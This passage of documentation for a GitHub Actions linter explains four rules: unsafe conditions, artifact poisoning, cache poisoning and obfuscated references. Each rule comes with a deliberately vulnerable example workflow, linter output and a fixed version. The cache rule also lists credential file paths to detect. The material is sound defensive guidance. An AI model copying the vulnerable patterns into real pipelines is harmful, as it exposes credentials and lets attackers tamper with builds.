```

```text
warning[unsafe-if-condition]: text around `${{ }}` makes the condition always true
 --> .github/workflows/example.yml:9:9
  |
9 |       - if: ${{ github.event_name }} == 'push'
  |         ^^ job `deploy`, step 1
  |
  = help: Conditions must not be constant, always true, or based on spoofable bot names.
  = note: same as zizmor: bot-conditions, unsound-condition; actionlint: if-cond; ghlint: DoubleCurlyIf

Checked 1 workflow file: 7 findings (1 warning, 6 notes).
1 finding has a fix: rerun with --fix.
```

Compliant:

```yaml
name: Deploy
on: [push]
permissions: {}
jobs:
  deploy:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - if: ${{ github.event_name == 'push' }}
        run: echo deploy
```

**How to fix.** `--fix` rewrites a condition that mixes `${{ }}` with text into one expression in a single
`${{ }}`; it wraps segments in parentheses where an adjacent operator binds tighter. It leaves constant conditions, bot
checks, and conditions it cannot join into one expression, such as a context outside `${{ }}` or a YAML style it
cannot rewrite without changing the file's meaning; the reasons are in [Fixes](../fixes.md). Replace a constant
condition with the check the job needs, and a bot check with a test of the pull request author or of the event's
own fields. To ignore a finding, see [ignoring findings](../configuration.md#ignoring-findings).

All fixtures for this rule: [examples](../rule-examples.md#unsafe-if-condition).

## `artifact-poisoning`

Artifacts from other runs must not be extracted into the workspace.

| Severity | Persona | Scope | Fix | Equivalent in |
|---|---|---|---|---|
| warning | regular | workflow | none | none |

**What it reports.** In a workflow triggered by `workflow_run`, a step that downloads an artifact of another run
(`actions/download-artifact` with a `run-id` input, or `dawidd6/action-download-artifact`) and whose `path`,
with spaces removed, does not start with `${{runner.temp}}` or `/tmp`. The comparison is on the text, so
`${{ runner.temp }}/x` counts, and a step without `path` extracts into the workspace. Downloads of the current run's
artifacts are not reported.

**Why it matters.** CodeQL's
[`actions/artifact-poisoning` query](https://codeql.github.com/codeql-query-help/actions/actions-artifact-poisoning-critical/)
names the attack: the artifact carries files the pull request's workflow chose, and extracting it into the workspace
lets them overwrite what the privileged job is about to run or read.

**Example.**

```yaml
name: Report
on:
  workflow_run:
    workflows: [CI]
    types: [completed]
permissions: {}
jobs:
  report:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - uses: actions/download-artifact@aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
        with:
          run-id: ${{ github.event.workflow_run.id }}
          github-token: ${{ github.token }}
```

```text
warning[artifact-poisoning]: artifact from another run is extracted into the workspace
  --> .github/workflows/example.yml:12:9
   |
12 |       - uses: actions/download-artifact@aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
   |         ^^^^ job `report`, step 1
   |
   = help: Artifacts from other runs must not be extracted into the workspace.

Checked 1 workflow file: 4 findings (2 warnings, 2 notes).
```

Compliant:

```yaml
name: Report
on:
  workflow_run:
    workflows: [CI]
    types: [completed]
permissions: {}
jobs:
  report:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - uses: actions/download-artifact@aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
        with:
          run-id: ${{ github.event.workflow_run.id }}
          github-token: ${{ github.token }}
          path: ${{ runner.temp }}/artifacts
```

**How to fix.** Extract into `${{ runner.temp }}` and read only the files the job expects, by name. Never add the
directory to `PATH`, source a script from it, or run anything it holds before checking it. `--fix` does not rewrite
the step, because the new path depends on what the job reads. To ignore a finding, see [ignoring findings](../configuration.md#ignoring-findings).

All fixtures for this rule: [examples](../rule-examples.md#artifact-poisoning).

## `cache-poisoning`

Caches must not be writable from low-trust triggers or restored into release builds.

| Severity | Persona | Scope | Fix | Equivalent in |
|---|---|---|---|---|
| warning | regular | workflow | none | zizmor: `cache-poisoning` |

**What it reports.** Four situations, and a fifth below. On a trigger outside the trusted set (`push`,
`workflow_dispatch`, `repository_dispatch`, `delete`, `registry_package`, `page_build`, `schedule`, `pull_request`,
`workflow_call`), a `cache-mode: write` or `write-only` on the workflow or on a job. When an outsider can start the run,
a job that calls a reusable workflow without `cache-mode` while the workflow sets none, because the called workflow may
ask for writes. On `pull_request_target` or `workflow_run`, a cache saved after the step that checked out the pull
request's head: the save lands in the base branch's cache scope, and the setup actions save in a post step at the end of
the job, with `setup-node` from v5 counted as caching unless `package-manager-cache: false` is set, because it caches
when `package.json`, which crosgha does not read, has a `packageManager` field. In a release build (the `release`
trigger, or `push` with `tags`), any step that uses a cache at all. `actions/cache/save` counts only when it runs after
the checkout, and `actions/cache/restore` never saves.

The fifth: an `actions/cache` or `actions/cache/save` step whose `path` covers a tool's login file. The files are:

- `~/.docker/config.json` ([Docker][docker-login])
- `~/.npmrc` ([npm][npmrc])
- `~/.pypirc` ([PyPI][pypirc])
- `~/.cargo/credentials.toml` and `~/.cargo/credentials` ([Cargo][cargo-home])
- `~/.git-credentials` and `~/.config/git/credentials` ([git][git-credential-store])

An exact file, or a directory above it, counts: `~/.cargo` does and `~/.cargo/registry` does not. `!` lines apply in
order, as `@actions/glob` applies them, and a glob pattern is not expanded. crosgha does not check that the file exists.
GitHub recommends that the cache path hold no "access tokens or login credentials", since anyone with read access can
read the cache ([dependency
caching](https://docs.github.com/en/actions/reference/workflows-and-actions/dependency-caching)).

[docker-login]: https://github.com/docker/cli/blob/f48774a628a65f8694836d17831a51b97b740f74/docs/reference/commandline/docker.md
[npmrc]: https://github.com/npm/cli/blob/7acc37758c66bd6c7fb04d80e21b61c2e886a71a/docs/lib/content/configuring-npm/npmrc.md
[pypirc]: https://github.com/pypa/packaging.python.org/blob/f4cfd2a4dabecadc445504a37c2a9c40b619be7a/source/specifications/pypirc.rst
[cargo-home]: https://github.com/rust-lang/cargo/blob/05ed604f24df8f0c1965e94fb53dc3522869612b/doc/book/src/guide/cargo-home.md
[git-credential-store]: https://github.com/git/git/blob/dec13ab65fd1479d0d70a320aeac692fd289dcf2/Documentation/git-credential-store.adoc

**Why it matters.** A cache the attacker's run writes is restored by later trusted runs, so build output, dependency
archives, or `PATH` entries come from code the attacker chose. GitHub documents the
[untrusted-trigger cache restriction](https://docs.github.com/en/actions/reference/workflows-and-actions/dependency-caching#bypassing-the-default-untrusted-trigger-cache-restriction)
that `cache-mode: write` reopens.

**Example.**

```yaml
name: Release
on:
  push:
    tags: ['v*']
permissions: {}
jobs:
  release:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - uses: actions/cache@aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
        with:
          path: ~/.cargo
          key: cargo
```

```text
warning[cache-poisoning]: cache path covers the login file `~/.cargo/credentials.toml`, and anyone with read access can read the cache
  --> .github/workflows/example.yml:11:9
   |
11 |       - uses: actions/cache@aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
   |         ^^^^ job `release`, step 1
   |
   = help: Caches must not be writable from low-trust triggers or restored into release builds.
   = note: same as zizmor: cache-poisoning

warning[cache-poisoning]: release build restores a cache that other runs can write
  --> .github/workflows/example.yml:11:9
   |
11 |       - uses: actions/cache@aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
   |         ^^^^ job `release`, step 1
   |
   = help: Caches must not be writable from low-trust triggers or restored into release builds.
   = note: same as zizmor: cache-poisoning

Checked 1 workflow file: 5 findings (2 warnings, 3 notes).
```

Compliant:

```yaml
name: Release
on:
  push:
    tags: ['v*']
permissions: {}
jobs:
  release:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - run: cargo build --release
```

**How to fix.** Keep caches out of release builds, or build the release in a job that restores nothing and verify the
artifacts another way. On a low-trust trigger, set `cache-mode: read` on the workflow, or `none` where nothing should
be restored, and never save a cache after running pull request code. `--fix` does not rewrite it. To ignore a finding, see
[ignoring findings](../configuration.md#ignoring-findings).

All fixtures for this rule: [examples](../rule-examples.md#cache-poisoning).

## `obfuscation`

`uses` paths and expressions must not hide what they reference.

| Severity | Persona | Scope | Fix | Equivalent in |
|---|---|---|---|---|
| warning | pedantic | workflow | none | zizmor: `obfuscation` |

**What it reports.** Two shapes. A `uses` path whose part before `@` holds `//`, a `.` or `..` segment, or a
trailing `/`, as in `actions//checkout` or `github/codeql-action/./init`; local actions (`./`, `$/`) and container
images (`docker://`) are exempt. An expression that is only a string literal, as in `${{ 'hello' }}`, or that contains
`github[` index syntax, as in `${{ github['event'] }}`, with one finding per YAML value. The first covers a job's `uses`
and every step's `uses`; the second covers any string in the file.

**Why it matters.** zizmor's `obfuscation` audit flags these forms because they obscure the target, so reviewers and
policies that match `uses` by name see the obfuscated text instead of the resolved reference.

**Example.**

```yaml
name: Obfuscation
on: [push]
permissions: {}
jobs:
  build:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - uses: actions//checkout@aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
      - run: echo ${{ 'hello' }}
```

```text
warning[obfuscation]: `uses` path contains redundant segments
 --> .github/workflows/example.yml:9:9
  |
9 |       - uses: actions//checkout@aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
  |         ^^^^ job `build`, step 1
  |
  = help: `uses` paths and expressions must not hide what they reference.
  = note: same as zizmor: obfuscation

warning[obfuscation]: expression hides a literal or a context path
  --> .github/workflows/example.yml:10:9
   |
10 |       - run: echo ${{ 'hello' }}
   |         ^^^ workflow
   |
   = help: `uses` paths and expressions must not hide what they reference.
   = note: same as zizmor: obfuscation

Checked 1 workflow file: 8 findings (2 warnings, 6 notes).
```

Compliant:

```yaml
name: Obfuscation
on: [push]
permissions: {}
jobs:
  build:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
      - run: echo hello
```

**How to fix.** Write the action path in its canonical form, with one `/` between segments and no `.` or `..`, and
write a context path in dotted form (`github.event.issue.title`). Replace a string literal in an expression with the
text it stands for. `--fix` does not rewrite either form. To ignore a finding, see [ignoring findings](../configuration.md#ignoring-findings).

All fixtures for this rule: [examples](../rule-examples.md#obfuscation).
